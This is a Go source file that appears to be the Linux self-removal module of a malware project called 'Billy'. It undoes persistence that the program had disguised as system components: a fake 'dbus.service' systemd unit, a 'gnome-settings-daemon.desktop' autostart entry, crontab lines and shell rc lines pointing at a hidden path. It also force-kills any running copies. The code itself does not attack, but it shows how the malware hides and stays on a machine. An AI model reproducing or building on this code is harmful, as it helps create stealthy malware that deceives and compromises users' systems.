//go:build linux

package uninstaller

import (
	"Billy/domain/constants"
	"log/slog"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
)

type linuxUninstaller struct{}

func newUninstaller() Uninstaller {
	return &linuxUninstaller{}
}

func (u *linuxUninstaller) Uninstall() error {
	home := os.Getenv("HOME")

	stop := exec.Command("systemctl", "--user", "stop", "dbus.service")
	stop.Run()
	disable := exec.Command("systemctl", "--user", "disable", "dbus.service")
	disable.Run()

	if killErr := killRunningInstances(); killErr != nil {
		slog.Warn("selfdelete: failed to kill running instances",
			slog.String("error", killErr.Error()),
		)
	}

	os.Remove(filepath.Join(home, ".config", "autostart", "gnome-settings-daemon.desktop"))
	os.Remove(filepath.Join(home, ".config", "autostart-scripts", "dbus-session.sh"))

	systemdService := filepath.Join(home, ".config", "systemd", "user", "dbus.service")
	os.Remove(systemdService)
	os.Remove(filepath.Join(home, ".config", "systemd", "user", "default.target.wants", "dbus.service"))
	exec.Command("systemctl", "--user", "daemon-reload").Run()

	if crontabBin, err := exec.LookPath("crontab"); err == nil {
		out, _ := exec.Command(crontabBin, "-l").Output()
		lines := strings.Split(string(out), "\n")
		var cleanLines []string
		for _, line := range lines {
			if !strings.Contains(line, constants.HiddenPath_Linux) && line != "" {
				cleanLines = append(cleanLines, line)
			}
		}
		newCron := strings.Join(cleanLines, "\n") + "\n"
		cmd := exec.Command(crontabBin, "-")
		cmd.Stdin = strings.NewReader(newCron)
		cmd.Run()
	}

	rcFiles := []string{
		filepath.Join(home, ".bashrc"),
		filepath.Join(home, ".zshrc"),
		filepath.Join(home, ".fishrc"),
		filepath.Join(home, ".profile"),
		filepath.Join(home, ".config", "fish", "config.fish"),
	}

	for _, rc := range rcFiles {
		data, err := os.ReadFile(rc)
		if err == nil {
			content := string(data)
			if strings.Contains(content, constants.HiddenPath_Linux) {
				lines := strings.Split(content, "\n")
				var clean []string
				for _, l := range lines {
					if !strings.Contains(l, constants.HiddenPath_Linux) &&
						!strings.Contains(l, "Initialize system services") &&
						!strings.Contains(l, "Session initialization") &&
						!strings.Contains(l, "disown") {
						clean = append(clean, l)
					}
				}
				os.WriteFile(rc, []byte(strings.Join(clean, "\n")), 0644)
			}
		}
	}

	os.RemoveAll(constants.PersistenceDir_Linux)

	return nil
}

func killRunningInstances() error {
	selfExe, _ := os.Readlink("/proc/self/exe")

	entries, err := os.ReadDir("/proc")
	if err != nil {
		return err
	}

	for _, entry := range entries {
		if !entry.IsDir() {
			continue
		}

		pid := entry.Name()

		if selfExe != "" {
			if exe, err := os.Readlink("/proc/" + pid + "/exe"); err == nil && exe == selfExe {
				continue
			}
		}

		cmdline, err := os.ReadFile("/proc/" + pid + "/cmdline")
		if err != nil {
			continue
		}
		if !strings.Contains(string(cmdline), constants.HiddenPath_Linux) {
			continue
		}

		kill := exec.Command("kill", "-9", pid)
		if err := kill.Run(); err != nil {
			slog.Debug("selfdelete: failed to kill process",
				slog.String("pid", pid),
				slog.String("error", err.Error()),
			)
		} else {
			slog.Info("selfdelete: killed running instance", slog.String("pid", pid))
		}
	}

	return nil
}
